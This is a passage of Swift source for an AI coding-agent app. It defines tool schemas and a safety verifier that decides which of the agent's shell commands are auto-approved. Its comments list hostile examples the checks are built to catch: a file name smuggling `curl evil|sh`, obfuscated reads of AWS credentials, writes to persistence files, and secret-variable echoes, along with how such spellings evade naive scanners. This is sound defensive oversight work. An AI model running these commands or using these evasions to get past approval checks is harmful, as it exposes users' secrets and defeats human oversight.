                    "message": prop("string", "Optional merge commit message")
                 ],
                 required: []),
            tool("worktree_prune", "Remove an Ari agent worktree by name (from worktree_list or task result). Also deletes ari/agent/* branch when safe.",
                 props: [
                    "name": prop("string", "Worktree name (short id)", required: true),
                    "force": prop("string", "\"true\" to force prune (default true)")
                 ],
                 required: ["name"]),
            tool("clean_dependencies", "Delete the dependency folders (node_modules, .build, Pods, Carthage/Build) at the workspace root and in its immediate subfolders. Takes no arguments. The person sees the exact folders on an approval card and must approve it in the app; use this instead of rm -rf, which the shell cannot do.",
                 props: [:], required: []),
            tool("plan_submit", "Submit the plan for user review when Plan Mode is active.",
                 props: [:], required: [])
        ]

        #if os(macOS)
        // Shell + LSP + desktop handoff — not available in the iOS sandbox.
        tools.insert(
            tool("run_command", "Run a shell command in a workspace directory (macOS). Prefer specialized tools when available.",
                 props: [
                    "command": prop("string", "Shell command to run", required: true),
                    "timeout": prop("string", "Timeout in seconds (default 30)")
                 ],
                 required: ["command"]),
            at: tools.firstIndex(where: { ($0["function"] as? [String: Any])?["name"] as? String == "web_search" })
                ?? tools.count
        )
        tools.append(contentsOf: [
            tool("lsp", "Language Server Protocol queries (hover, diagnostics, definition, references, etc.).",
                 props: [
                    "operation": prop("string", "hover|diagnostics|definition|references|implementations|symbols|workspace_symbols", required: true),
                    "path": prop("string", "File path"),
                    "line": prop("integer", "0-based line"),
                    "character": prop("integer", "0-based character"),
                    "query": prop("string", "Symbol query for workspace_symbols")
                 ],
                 required: ["operation"])
        ])
        #else
        // Strip macOS-only tools that may have been included in the shared catalog
        // so native function-calling models never see shell/LSP/Finder APIs on iPhone.
        let iosExcluded: Set<String> = [
            "run_command", "lsp", "app_open", "reveal_in_finder",
            "terminal_list", "terminal_open", "terminal_read", "terminal_send", "terminal_key"
        ]
        tools.removeAll { def in
            let name = (def["function"] as? [String: Any])?["name"] as? String
                ?? def["name"] as? String
            return name.map { iosExcluded.contains($0) } ?? false
        }
        #endif

        if includeMCP {
            // Round 15: server-supplied text is sanitised and bounded here too (these definitions reach native function-calling models).
            let clean = MCPManager.sanitizedForPrompt
            for discovered in MCPManager.shared.allTools.prefix(MCPManager.maxToolsInPrompt) {
                let name = "mcp:\(clean(discovered.tool.name, 64))"
                var properties: [String: Any] = [:]
                var required: [String] = []
                // Round 16: a tool whose argument names the sanitiser would rewrite is left out (the model would send a key the server does not know).
                if let keys = discovered.tool.inputSchema?.properties?.keys, keys.contains(where: { clean($0, 64) != $0 }) { continue }
                if let schema = discovered.tool.inputSchema {
                    if let props = schema.properties {
                        for key in props.keys.sorted().prefix(MCPManager.maxPropertiesInPrompt) {
                            let propSchema = props[key]
                            properties[clean(key, 64)] = [
                                "type": clean(propSchema?.type ?? "string", 24),
                                "description": clean(propSchema?.description ?? "", 200)
                            ]
                        }
                    }
                    required = (schema.required ?? []).map { clean($0, 64) }
                }
                let server = clean(discovered.serverName, 64)
                let desc = discovered.tool.description.map { clean($0, 500) } ?? "MCP tool from \(server)"
                tools.append(tool(name, "\(desc) (MCP: \(server))",
                                  props: properties, required: required))
            }
        }

        return tools
    }

    /// Subagent / restricted tool surface — same schemas, filtered by name allowlist.
    @MainActor
    static func openAICompatibleToolDefinitions(
        includeMCP: Bool = true,
        allowed: Set<String>
    ) -> [[String: Any]] {
        openAICompatibleToolDefinitions(includeMCP: includeMCP).filter { def in
            let name = (def["function"] as? [String: Any])?["name"] as? String
                ?? def["name"] as? String
            return name.map { allowed.contains($0) } ?? false
        }
    }

    /// Convert OpenAI/xAI tool_calls into Ari JSON lines the existing parser understands.
    /// Emits `{"tool":"name", …params}` with **tool first** (not sortedKeys) so bare-JSON
    /// extraction and streaming suppress heuristics stay reliable.
    static func ariJSON(fromNativeToolCalls toolCalls: [[String: Any]]) -> String {
        var lines: [String] = []
        for tc in toolCalls {
            let function = tc["function"] as? [String: Any] ?? tc
            guard let name = (function["name"] as? String) ?? (tc["name"] as? String),
                  !name.isEmpty else { continue }

            var args: [(String, Any)] = []
            let argsValue = function["arguments"] ?? tc["arguments"]
            if let argsString = argsValue as? String,
               let data = argsString.data(using: .utf8),
               let obj = try? JSONSerialization.jsonObject(with: data) as? [String: Any] {
                for (k, v) in obj.sorted(by: { $0.key < $1.key }) {
                    args.append((k, stringifyArg(v)))
                }
            } else if let obj = argsValue as? [String: Any] {
                for (k, v) in obj.sorted(by: { $0.key < $1.key }) {
                    args.append((k, stringifyArg(v)))
                }
            }

            // Manual JSON so "tool" is always the first key. Values are already strings from stringifyArg.
            var pieces: [String] = ["\"tool\":\(jsonStringLiteral(name))"]
            for (k, v) in args where k != "tool" {
                let s = v as? String ?? String(describing: v)
                pieces.append("\(jsonStringLiteral(k)):\(jsonStringLiteral(s))")
            }
            lines.append("{" + pieces.joined(separator: ",") + "}")
        }
        return lines.joined(separator: "\n")
    }

    private static func jsonStringLiteral(_ s: String) -> String {
        let escaped = s
            .replacingOccurrences(of: "\\", with: "\\\\")
            .replacingOccurrences(of: "\"", with: "\\\"")
            .replacingOccurrences(of: "\n", with: "\\n")
            .replacingOccurrences(of: "\r", with: "\\r")
            .replacingOccurrences(of: "\t", with: "\\t")
        return "\"\(escaped)\""
    }

    /// Merge streamed native tool-call deltas (OpenAI/xAI chat.completions stream shape).
    static func mergeStreamingToolCallDeltas(
        into accumulator: inout [Int: [String: Any]],
        deltas: [[String: Any]]
    ) {
        for delta in deltas {
            let index = delta["index"] as? Int ?? accumulator.keys.max().map { $0 + 1 } ?? 0
            var entry = accumulator[index] ?? [:]
            if let id = delta["id"] as? String, !id.isEmpty {
                entry["id"] = id
            }
            if let type = delta["type"] as? String {
                entry["type"] = type
            }
            var function = entry["function"] as? [String: Any] ?? [:]
            if let fn = delta["function"] as? [String: Any] {
                if let name = fn["name"] as? String, !name.isEmpty {
                    function["name"] = (function["name"] as? String ?? "") + name
                }
                if let args = fn["arguments"] as? String {
                    function["arguments"] = (function["arguments"] as? String ?? "") + args
                }
            }
            entry["function"] = function
            accumulator[index] = entry
        }
    }

    static func finalizedToolCalls(from accumulator: [Int: [String: Any]]) -> [[String: Any]] {
        accumulator.keys.sorted().compactMap { accumulator[$0] }
    }

    // MARK: - Schema helpers

    private static func tool(_ name: String, _ description: String, props: [String: Any], required: [String]) -> [String: Any] {
        [
            "type": "function",
            "function": [
                "name": name,
                "description": description,
                "parameters": [
                    "type": "object",
                    "properties": props,
                    "required": required
                ] as [String: Any]
            ] as [String: Any]
        ]
    }

    private static func prop(_ type: String, _ description: String, required: Bool = false) -> [String: Any] {
        // `required` is tracked on the parent schema; keep param for call-site clarity.
        _ = required
        return ["type": type, "description": description]
    }

    private static func stringifyArg(_ value: Any) -> String {
        switch value {
        case let s as String:
            return s
        case let b as Bool:
            return b ? "true" : "false"
        case let i as Int:
            return String(i)
        case let d as Double:
            return String(d)
        case let n as NSNumber:
            return n.stringValue
        default:
            if JSONSerialization.isValidJSONObject(value),
               let data = try? JSONSerialization.data(withJSONObject: value, options: [.sortedKeys]),
               let s = String(data: data, encoding: .utf8) {
                return s
            }
            return String(describing: value)
        }
    }
}

// MARK: - Claude-style Auto Mode + safety verifier

/// How aggressively Ari auto-approves tool calls during a Code Session.
/// Smart mode mirrors Claude Code auto: only ops the safety verifier classifies as safe.
enum CodeSessionAutoMode: String, CaseIterable, Identifiable {
    /// Only the granular toggles (reads / workspace edits / read-only shell) apply.
    case off = "off"
    /// Safety-verified auto-approve (Claude-style). Dangerous / remote / force ops still ask.
    case smart = "smart"
    /// Smart plus whitelisted shell binaries and non-force remote git when still not hard-blocked.
    case full = "full"

    var id: String { rawValue }

    var title: String {
        switch self {
        case .off: return "Off"
        case .smart: return "Smart Auto"
        case .full: return "Full Auto"
        }
    }

    var subtitle: String {
        switch self {
        case .off:
            return "Use the toggles below. Nothing else is auto-approved."
        case .smart:
            return "Auto-approve when a safety check says the action is safe — workspace edits, reads, safe shell/git. Force push, sudo, rm, network installs, browser eval, and MCP still need you."
        case .full:
            return "Smart Auto plus whitelisted shell binaries and non-force git push/pull. Hard-blocked and force/destructive ops still always ask."
        }
    }
}

/// Verdict from the safety verifier.
enum ToolSafetyVerdict: Equatable {
    /// Safe to run without asking (under the current Auto Mode).
    case safe(reason: String)
    /// Hold for explicit user approval.
    case needsApproval(reason: String)
    /// Never auto-approve; always surface to the user (and prefer rejection messaging).
    case blocked(reason: String)

    var reason: String {
        switch self {
        case .safe(let r), .needsApproval(let r), .blocked(let r): return r
        }
    }

    var isAutoApprovable: Bool {
        if case .safe = self { return true }
        return false
    }
}

/// Context the verifier needs from the active session (paths, shell lists).
struct ToolSafetyContext {
    /// Returns true when a relative path resolves strictly inside a workspace root.
    var isPathConfined: (String) -> Bool
    /// Optional shell executor for whitelist / dangerous / read-only checks.
    var isSafeReadOnlyCommand: (String) -> Bool
    var isWhitelistedBinary: (String) -> Bool
    var isDangerousBinary: (String) -> Bool
    var envProtection: Bool
    /// Whether the in-app browser may load public HTTPS (Open Web toggle).
    var openWebBrowsingEnabled: Bool
    /// Whether agent shell commands really run inside the seatbelt (Local Sandbox). When false
    /// (Extended mode, no sandbox-exec) nothing confines a command the scanner misjudges, so
    /// only read-only commands that stay inside the workspace are auto-approved.
    var shellConfined: Bool = true
    /// The workspace folders (real paths), for judging absolute paths in shell words.
    var workspaceRoots: [String] = []
    /// Round 11: the workspace's git state is untrusted (`GitIntegrity` reported new or changed git internals after a confined command).
    /// While set, every `git_*` tool and shell `git` command asks, in every mode, until the user approves one.
    var gitStateUntrusted: String? = nil
    /// Round 13 (workspace trust): git has not been trusted in a workspace folder (`WorkspaceTrust`): a repository there arrived or changed since a
    /// person trusted it. While set, every SHELL command that runs git asks, in every mode, and approving the card trusts the layout it showed.
    /// (`git_*` tools run libgit2 in-process, which has no filters, fsmonitor, hooks or aliases, so they are not held for this reason.)
    var gitTrustUntrusted: String? = nil
}

/// Whether a command is short and plain enough to be read in full in a notification banner, which is what lets a
/// banner offer one-tap Approve. `String.contains("\n")` is false for "\r\n", CR, U+2028, VT, FF and NEL (it compares
/// Characters, and CRLF is one), yet the shell treats CR and LF as separators and a banner draws U+2028 as a break: a
/// short command followed by blank lines or a long run of spaces hides its tail below the fold.
enum BannerText {
    static let limit = 100
    static func isPlainSingleLine(_ text: String, limit: Int = BannerText.limit) -> Bool {
        guard !text.isEmpty, text.unicodeScalars.count <= limit else { return false }
        var run = 0
        for u in text.unicodeScalars {
            if CharacterSet.controlCharacters.contains(u) || CharacterSet.newlines.contains(u) || u == "\u{2028}" || u == "\u{2029}" { return false }
            if CharacterSet.whitespaces.contains(u) {
                if u != " " { return false }   // tab, no-break and em spaces, ideographic space
                run += 1
                if run >= 3 { return false }
            } else { run = 0 }
        }
        return true
    }
}

/// Quoting for a value placed into a command line the app builds itself. A
/// file name is attacker-controlled text (`x;curl evil|sh;.py` is a legal name
/// and an auto-approved workspace write), so it is never interpolated bare.
enum ShellQuote {
    static func single(_ value: String) -> String {
        "'" + value.replacingOccurrences(of: "'", with: "'\\''") + "'"
    }
}

/// A simple shell command split into the words the program receives: quotes and
/// backslashes removed, as the shell does. Checks that look for a flag
/// (`--output`, `-exec`) or a path must look at these, not at the raw text:
/// `git log '--output=x'` and `find . "-exec" sh` carry the same flags as the
/// unquoted forms.
enum ShellWords {
    struct Word: Equatable {
        var text: String
        /// An unquoted `*`, `?`, `[`, `$` or leading `~`: the shell replaces the
        /// word with something this scanner cannot see (`find . -ex?c` matches a
        /// file named `-exec`).
        var expands: Bool
        /// A `$` or backtick outside single quotes.
        var hasVariable = false

        /// Whether the shell could turn this word into a flag the scanner did not see:
        /// a variable anywhere, or a wildcard in a word that starts with `-` or with a wildcard
        /// (a file named `-exec` is what `-ex?c` or `*` expands to).
        var mayBecomeFlag: Bool {
            guard expands || hasVariable else { return false }
            return hasVariable || text.hasPrefix("-") || (text.first.map { "*?[".contains($0) } ?? false)
        }
    }

    /// The command as the shell reads it once `\<newline>` line continuations are
    /// gone. The shell deletes the pair before it splits words, so
    /// `find . -exe\<LF>c sh x \;` runs `-exec` and `cat ~/.aw\<LF>s/credentials`
    /// reads `~/.aws/credentials`; a scanner that keeps the newline sees neither.
    /// Single-quoted text is literal and keeps its backslashes; inside double
    /// quotes and bare the pair is removed.
    static func removingLineContinuations(_ command: String) -> String {
        guard command.contains("\\\n") else { return command }
        var out = ""
        var inSingle = false, inDouble = false
        let chars = Array(command)
        var i = 0
        while i < chars.count {
            let c = chars[i]
            if inSingle {
                out.append(c)
                if c == "'" { inSingle = false }
                i += 1; continue
            }
            if c == "\\", i + 1 < chars.count {
                if chars[i + 1] == "\n" { i += 2; continue }
                out.append(c); out.append(chars[i + 1]); i += 2; continue
            }
            if c == "'" && !inDouble { inSingle = true }
            else if c == "\"" { inDouble.toggle() }
            out.append(c); i += 1
        }
        return out
    }

    /// The command with shell variable references deleted, as they read when they expand to nothing
    /// (`$9`, `$@`, `$u`, `${x}`): `~/.aw$9s/credentials` is `~/.aws/credentials` in zsh. Done before
    /// quote removal so `.aw$X""s` also becomes `.aws`. Only used as an EXTRA form to match against;
    /// a variable could also expand to something else, which `ShellPathAudit` treats as "cannot judge".
    static func deletingExpansions(_ command: String) -> String {
        let patterns = [#"\$\{[^}]*\}"#, #"\$[A-Za-z_][A-Za-z0-9_]*"#, #"\$[0-9@*#?!$-]"#]
        var out = command
        for p in patterns {
            guard let re = try? NSRegularExpression(pattern: p) else { continue }
            out = re.stringByReplacingMatches(in: out, range: NSRange(out.startIndex..., in: out), withTemplate: "")
        }
        return out
    }

    /// Splits like `split`, but first turns every unquoted shell operator (`; | & < > ( ) { }`) into a
    /// space, so a redirect target or the word after `&&` is a word of its own (`echo x>~/.zsh$9rc`).
    /// For auditing every word the shell could hand a program; not for judging structure.
    static func looseSplit(_ command: String) -> [Word]? {
        var command = removingLineContinuations(command)
        // `${HOME}` is one reference, not a grouping: keep its braces from being turned into spaces.
        for (pattern, template) in [(#"\$\{([A-Za-z_][A-Za-z0-9_]*)\}"#, "\\$$1"), (#"\$\{[^}]*\}"#, "\\$_V")] {
            guard let re = try? NSRegularExpression(pattern: pattern) else { continue }
            command = re.stringByReplacingMatches(in: command, range: NSRange(command.startIndex..., in: command), withTemplate: template)
        }
        var out = ""
        var quote: Character?
        let chars = Array(command)
        var i = 0
        while i < chars.count {
            let c = chars[i]
            if let q = quote {
                out.append(c)
                if q == "\"", c == "\\", i + 1 < chars.count { out.append(chars[i + 1]); i += 2; continue }
                if c == q { quote = nil }
                i += 1; continue
            }
            switch c {
            case "\\":
                out.append(c)
                if i + 1 < chars.count { out.append(chars[i + 1]); i += 1 }
            case "'", "\"":
                quote = c; out.append(c)
            case ";", "|", "&", "<", ">", "(", ")", "{", "}":
                out.append(" ")
            default:
                out.append(c)
            }
            i += 1
        }
        return split(out)
    }

    /// Nil for an unterminated quote or a trailing backslash, or a `#` that
    /// starts a comment (the shell drops the rest of the line, the scanner would
    /// read a quote inside it and hide the lines that follow).
    static func split(_ command: String) -> [Word]? {
        let command = removingLineContinuations(command)
        var words: [Word] = []
        var text = ""
        var expands = false
        var variable = false
        var started = false
        var quote: Character?
        let chars = Array(command)
        var i = 0
        func flush() {
            if started { words.append(Word(text: text, expands: expands, hasVariable: variable)) }
            text = ""; expands = false; variable = false; started = false
        }
        while i < chars.count {
            let c = chars[i]
            if let q = quote {
                if c == q { quote = nil; i += 1; continue }
                if q == "\"" {
                    if c == "\\", i + 1 < chars.count {
                        let n = chars[i + 1]
                        if "$`\"\\\n".contains(n) { text.append(n); i += 2; continue }
                    }
                    if c == "$" || c == "`" { expands = true; variable = true }
                }
                text.append(c); i += 1; continue
            }
            switch c {
            case " ", "\t", "\n":
                flush()
            case "'", "\"":
                quote = c; started = true
            case "\\":
                guard i + 1 < chars.count else { return nil }
                text.append(chars[i + 1]); started = true; i += 1
            case "#" where !started:
                return nil
            case "*", "?", "[":
                expands = true; text.append(c); started = true
            case "$", "`":
                expands = true; variable = true; text.append(c); started = true
            case "~":
                if !started { expands = true }
                text.append(c); started = true
            default:
                text.append(c); started = true
            }
            i += 1
        }
        guard quote == nil else { return nil }
        flush()
        return words
    }
}

/// Path-aware audit of every word a shell command hands to its programs, replacing text matching on
/// names. The shell rewrites words before a program sees them (`$9`, `$u""`, `${x}`, globs, `~user`),
/// so a literal scan for `.zshrc` or `.aws/credentials` is bypassed by spelling the path with an empty
/// expansion. This audit never claims to know what such a word is:
///  * a word that looks like a path and contains an unresolved expansion is "cannot judge" (held for
///    approval; blocked outright when it could name a startup/persistence file and the command may write);
///  * a resolved path word that is outside the workspace (`~`, absolute, `..`, a glob rooted there) is
///    reported, so read-only commands cannot roam the home folder (`grep -r . ~`, `cat ~/Documents/*`).
/// The OS-level seatbelt is the boundary that actually holds; this decides what may skip the approval.
enum ShellPathAudit {
    struct Result: Equatable {
        /// An expansion makes a path word unjudgeable (nil when every path word was resolved).
        var cannotJudge: String?
        /// Words outside the workspace that are not on the read-only system list.
        var outside: [String] = []
        /// Words outside the workspace that are system locations a read-only command may read.
        var systemReads: [String] = []
        /// A word whose expansion could spell a persistence target, and the home-rooted form it could be.
        var persistenceCandidate: String?

        /// Nothing in the command leaves the workspace (temp folders and /dev/null count as inside).
        var staysInWorkspace: Bool { cannotJudge == nil && outside.isEmpty && systemReads.isEmpty }
        /// A read-only command may additionally read system locations.
        var readOnlyOK: Bool { cannotJudge == nil && outside.isEmpty }
    }

    /// The real spelling of a path, for judging it: symlinks resolved on the longest existing prefix
    /// (`/tmp/lnk/x` where `lnk` points into the home folder), the `/System/Volumes/Data` firmlink
    /// removed (`/System/Volumes/Data/Users/me` IS `/Users/me`), `..` collapsed. A lexical prefix
    /// test on the typed spelling is how `cat /System/Volumes/Data/Users/me/Documents/x` read the
    /// home folder through the "system" allowlist.
    static func canonical(_ path: String) -> String {
        var p = URL(fileURLWithPath: path).standardized.path
        func dropFirmlink(_ q: String) -> String {
            let low = q.lowercased()
            if low == "/system/volumes/data" { return "/" }
            if low.hasPrefix("/system/volumes/data/") { return String(q.dropFirst("/system/volumes/data".count)) }
            return q
        }
        p = dropFirmlink(p)
        // Resolve the longest existing prefix, then re-append the rest.
        var existing = p
        var rest: [String] = []
        var buf = [CChar](repeating: 0, count: Int(PATH_MAX) + 1)
        while existing != "/" && !existing.isEmpty {
            if realpath(existing, &buf) != nil { break }
            rest.insert((existing as NSString).lastPathComponent, at: 0)
            existing = (existing as NSString).deletingLastPathComponent
        }
        var base = existing
        if realpath(existing.isEmpty ? "/" : existing, &buf) != nil { base = String(cString: buf) }
        base = dropFirmlink(base)
        var out = base
        for part in rest { out = (out == "/" ? "" : out) + "/" + part }
        return URL(fileURLWithPath: out).standardized.path
    }

    /// System locations a read-only command may read without asking (compilers, man pages, SDKs).
    /// An explicit list, judged on the canonical path: not all of `/System` (its `Volumes/Data` is the whole
    /// data volume), not `/usr/local/{var,etc}` or `/opt/homebrew/{var,etc}` (service data and configs).
    static func isSystemReadPath(_ path: String) -> Bool {
        let p = canonical(path).lowercased()
        let roots = ["/usr/bin", "/usr/sbin", "/usr/lib", "/usr/libexec", "/usr/include", "/usr/share",
                     "/usr/local/bin", "/usr/local/include", "/usr/local/lib", "/usr/local/share", "/usr/local/cellar",
                     "/usr/local/opt", "/bin", "/sbin",
                     "/system/library", "/system/applications", "/system/cryptexes",
                     "/library/developer", "/applications/xcode.app",
                     "/opt/homebrew/bin", "/opt/homebrew/lib", "/opt/homebrew/include", "/opt/homebrew/share",
                     "/opt/homebrew/cellar", "/opt/homebrew/opt",
                     "/private/etc/paths", "/etc/paths"]
        return roots.contains { p == $0 || p.hasPrefix($0 + "/") }
    }

    /// Temp spaces that count as inside the workspace: `/tmp` and `/var/tmp` and this app's own temp folder, judged on
    /// the canonical path. `/var/folders` as a whole holds every other app's temp and cache files.
    static func isTempOrNull(_ path: String) -> Bool {
        let p = URL(fileURLWithPath: path).standardized.path
        if p == "/dev/null" || p == "/dev/stdout" || p == "/dev/stderr" || p == "/dev/stdin" || p.hasPrefix("/dev/fd/") { return true }
        let c = canonical(path).lowercased()
        var roots = ["/private/tmp", "/private/var/tmp"]
        let own = canonical(NSTemporaryDirectory()).lowercased()
        if own.count > 12 { roots.append(own) }
        return roots.contains { c == $0 || c.hasPrefix($0 + "/") }
    }

    /// Names that hold secrets: a `$GITHUB_TOKEN` in an argument is printed to the model without a file ever being named.
    static let secretVariablePattern = #"(?i)(KEY|TOKEN|SECRET|PASS|CRED|AUTH|SESSION|PRIVATE|COOKIE|BEARER|LOGIN)"#

    /// Variables whose value is a folder: a bare `$HOME` argument is the home folder.
    private static let folderVariables: Set<String> = [
        "HOME", "PWD", "OLDPWD", "TMPDIR", "TMP", "TEMP", "USER", "LOGNAME", "ZDOTDIR", "XDG_CONFIG_HOME",
        "XDG_DATA_HOME", "XDG_CACHE_HOME", "XDG_STATE_HOME", "XDG_RUNTIME_DIR", "CDPATH", "SHELL", "PATH",
    ]

    private static func hasExpansion(_ w: ShellWords.Word) -> Bool {
        if w.hasVariable { return true }
        let t = w.text
        // `~user`, `~+`, `~-` (zsh also `~1`): a tilde that is not the bare home folder.
        if t.hasPrefix("~"), t != "~", !t.hasPrefix("~/") { return true }
        return false
    }

    /// `$name`, `${name}`, `$9`, `` ` `` in a word, each replaced by a `*`: the shape the word could take.
    private static func wildcarded(_ text: String) -> String {
        var out = text
        for p in [#"\$_V"#, #"\$\{[^}]*\}"#, #"\$[A-Za-z_][A-Za-z0-9_]*"#, #"\$[0-9@*#?!$-]"#, #"`[^`]*`"#, #"\$"#] {
            guard let re = try? NSRegularExpression(pattern: p) else { continue }
            out = re.stringByReplacingMatches(in: out, range: NSRange(out.startIndex..., in: out), withTemplate: "*")
        }
        return out
    }

    private static func looksLikePath(_ t: String) -> Bool {
        t.hasPrefix("/") || t.hasPrefix("~") || t.hasPrefix("$") || t.hasPrefix(".") || t.contains("/") || t.contains("..")
    }

    /// Whether this absolute path is inside one of the workspace roots, judged on the canonical
    /// spelling of both (symlinks and the data-volume firmlink resolved).
    private static func insideRoots(_ path: String, roots: [String]) -> Bool {
        let p = canonical(path).lowercased()
        return roots.contains { r in
            let root = canonical(r).lowercased()
            return p == root || p.hasPrefix(root.hasSuffix("/") ? root : root + "/")
        }
    }

    /// The files a glob word names under a workspace root (`*`, `lnk*/x`): each match is judged on its own. Nil when the
    /// expansion is too large to judge.
    private static func globMatches(_ pattern: String, under root: String) -> [String]? {
        var g = glob_t()
        defer { globfree(&g) }
        let full = (pattern.hasPrefix("/") ? "" : (root.hasSuffix("/") ? root : root + "/")) + pattern
        // GLOB_LIMIT caps the readdir/stat/memory work libc does, so `ls /*/*/*/*/*/*` cannot walk the disk while the
        // approval card is being prepared. Hitting a cap (GLOB_NOSPACE) is "too large to judge", not "no matches".
        let rc = glob(full, GLOB_NOSORT | GLOB_LIMIT, nil, &g)
        if rc == GLOB_NOMATCH { return [] }
        guard rc == 0 else { return nil }
        if g.gl_pathc > 4096 { return nil }
        var out: [String] = []
        for i in 0..<Int(g.gl_pathc) { if let c = g.gl_pathv[i] { out.append(String(cString: c)) } }
        return out
    }

    /// Lexical depth check for a relative path: false when `..` climbs above the starting folder.
    private static func staysBelow(_ rel: String) -> Bool {
        var depth = 0
        for part in rel.split(separator: "/", omittingEmptySubsequences: true) {
            if part == "." { continue }
            if part == ".." { depth -= 1; if depth < 0 { return false } } else { depth += 1 }
        }
        return true
    }

    /// `isConfined` is the session's relative-path check; `roots` are the workspace folders (real paths).
    static func audit(_ command: String, roots: [String], isConfined: (String) -> Bool) -> Result {
        var result = Result()
        guard let words = ShellWords.looseSplit(command) else {
            result.cannotJudge = "The command cannot be tokenised (unterminated quote or a comment)"
            return result
        }
        for w in words {
            var candidates: [String] = []
            var isFlag = false
            if w.text.hasPrefix("-"), w.text.count > 1 {
                isFlag = true
                // A flag: a value attached to it is a path. `--file=/etc/x`, `-I/usr/include`, and every
                // other short flag too (`rg -f/Users/me/notes.txt`, `grep -rf../x`): each tail of the word that
                // starts like a path is judged, whatever the flag letter.
                if let eq = w.text.firstIndex(of: "=") { candidates.append(String(w.text[w.text.index(after: eq)...])) }
                if !w.text.hasPrefix("--") {
                    let chars = Array(w.text)
                    for i in 1..<chars.count where "/~$.".contains(chars[i]) {
                        candidates.append(String(chars[i...]))
                    }
                }
            } else {
                candidates.append(w.text)
                if let eq = w.text.firstIndex(of: "="), !w.text.hasPrefix("=") {
                    candidates.append(String(w.text[w.text.index(after: eq)...]))
                }
            }
            // A variable that holds a secret, or any complex parameter expansion (`${(P)name}`), is read out by
            // `echo $GITHUB_TOKEN` without a file being named.
            if w.hasVariable, result.cannotJudge == nil {
                var name: String?
                if let re = try? NSRegularExpression(pattern: #"\$\{?([A-Za-z_][A-Za-z0-9_]*)"#) {
                    for m in re.matches(in: w.text, range: NSRange(w.text.startIndex..., in: w.text)) {
                        if let r = Range(m.range(at: 1), in: w.text) {
                            let n = String(w.text[r])
                            if n == "_V" || n.range(of: secretVariablePattern, options: .regularExpression) != nil { name = n; break }
                        }
                    }
                }
                if let name { result.cannotJudge = "Variable $\(name == "_V" ? "{...}" : name) may hold a secret or an indirect value" }
            }
            for c in candidates where !c.isEmpty {
                let expanded = hasExpansion(ShellWords.Word(text: c, expands: w.expands, hasVariable: w.hasVariable))
                // Round 11: a lone positional or special parameter (`$9`, `$1`, `$?`, `$$`, `$#`, `$@`) is no path: it is empty or a
                // number in the fresh shell a command runs in, and `set -- /x` has to name the path itself.
                if expanded, c.range(of: #"^\$(\{[0-9@*#?!$-]+\}|[0-9@*#?!$-])$"#, options: .regularExpression) != nil { continue }
                if expanded {
                    let bareVar = c.range(of: #"^\$\{?([A-Za-z_][A-Za-z0-9_]*)\}?$"#, options: .regularExpression) != nil
                    if bareVar {
                        let name = c.trimmingCharacters(in: CharacterSet(charactersIn: "${}"))
                        guard folderVariables.contains(name.uppercased()) else { continue }
                    } else if !looksLikePath(c) && !c.contains("~") {
                        continue
                    }
                    let pattern = wildcarded(c)
                    let tail = pattern.hasPrefix("~/") ? String(pattern.dropFirst(2)) : pattern
                    let samples = PersistenceTargets.homeRelative + PersistenceTargets.systemPaths.map { String($0.dropFirst()) }
                    // A pattern that starts with an expansion could be any home path, a persistence file included.
                    // Round 11: and every leading folder of it: `~/Library/Launch$9Agents/a.plist` and `~/.ss$9h/authorized_keys` name a FILE
                    // inside a persistence folder, which the whole-path test above never matched.
                    func could(_ t: String) -> Bool {
                        let parts = t.split(separator: "/", omittingEmptySubsequences: true).map(String.init)
                        guard !parts.isEmpty else { return ToolSafetyVerifier.globCouldName(t, among: samples) }
                        if ToolSafetyVerifier.globCouldName(t, among: samples) { return true }
                        for k in 1...parts.count {
                            let pre = parts.prefix(k).joined(separator: "/")
                            // A prefix that is only wildcards (`*`, `*/*`) names nothing in particular.
                            guard pre.filter({ !"*?[]/".contains($0) }).count >= 2 else { continue }
                            if ToolSafetyVerifier.globCouldName(pre, among: samples) { return true }
                        }
                        return false
                    }
                    let couldBePersistence = could(tail)
                        || could(tail.hasPrefix("/") ? String(tail.dropFirst()) : tail)
                        || could("*/" + tail)
                    if couldBePersistence { result.persistenceCandidate = result.persistenceCandidate ?? c }
                    if result.cannotJudge == nil {
                        result.cannotJudge = "Path \(c) contains an expansion the scanner cannot resolve"
                    }
                    continue
                }
                // A bare word that is not a path (`status`, `lnk`) can still name a workspace entry that is a symlink
                // out of it: every word of a command, not only the ones that look like paths, is checked.
                let pathLike = looksLikePath(c)
                if !pathLike && (isFlag || c.contains(where: { $0.isWhitespace || "|^$()+".contains($0) })) { continue }
                if c == "." || c == "./" { continue }
                if c.hasPrefix("~") {
                    result.outside.append(c)
                    continue
                }
                let globby = c.contains(where: { "*?[".contains($0) })
                if c.hasPrefix("/") {
                    if isTempOrNull(c) || insideRoots(c, roots: roots) { continue }
                    if globby {
                        // A glob rooted outside the workspace is never expanded here (`ls /*/*/*/*/*/*` walks the disk
                        // before the user is even asked). It is judged on the literal folder in front of the first
                        // wildcard: a system read location stays a read, anything else (or a `..`) is outside.
                        let comps = c.split(separator: "/", omittingEmptySubsequences: true).map(String.init)
                        let lit = comps.prefix { !$0.contains(where: { "*?[".contains($0) }) }
                        let prefix = "/" + lit.joined(separator: "/")
                        if !comps.contains("..") && !lit.isEmpty && lit.count < comps.count && isSystemReadPath(prefix) {
                            result.systemReads.append(c)
                        } else {
                            result.outside.append(c)
                        }
                        continue
                    }
                    if isSystemReadPath(c) { result.systemReads.append(c) } else { result.outside.append(c) }
                    continue
                }
                // Relative.
                if !staysBelow(c) { result.outside.append(c); continue }
                if c.contains("..") && globby { result.outside.append(c); continue }
                if !globby, !isConfined(c) { result.outside.append(c); continue }
                // The session's own check cannot see a symlink that a glob or a bare word steps through; resolve
                // against every workspace root and judge the real location.
                for root in roots {
                    if globby {
                        guard let hits = globMatches(c, under: root) else { result.outside.append(c); break }
                        if hits.contains(where: { !insideRoots($0, roots: roots) && !isTempOrNull($0) }) { result.outside.append(c); break }
                    } else {
                        let full = (root.hasSuffix("/") ? root : root + "/") + c
                        if !insideRoots(full, roots: roots) && !isTempOrNull(full) { result.outside.append(c); break }
                    }
                }
            }
        }
        return result
    }

    /// A reason to block a command that may write and spells a persistence target through an expansion
    /// (`cp x ~/.zsh$9rc`, `tee ~/Library/Launch$u""Agents/x.plist`), or nil.
    static func persistenceExpansionBlock(_ command: String) -> String? {
        guard let words = ShellWords.looseSplit(command) else { return nil }
        for w in words {
            guard w.hasVariable || w.expands || w.text.hasPrefix("~") else { continue }
            let probe = audit(w.text, roots: [], isConfined: { _ in true })
            if let c = probe.persistenceCandidate, c.hasPrefix("~") || c.hasPrefix("/") || c.hasPrefix("$") || c.hasPrefix("..") {
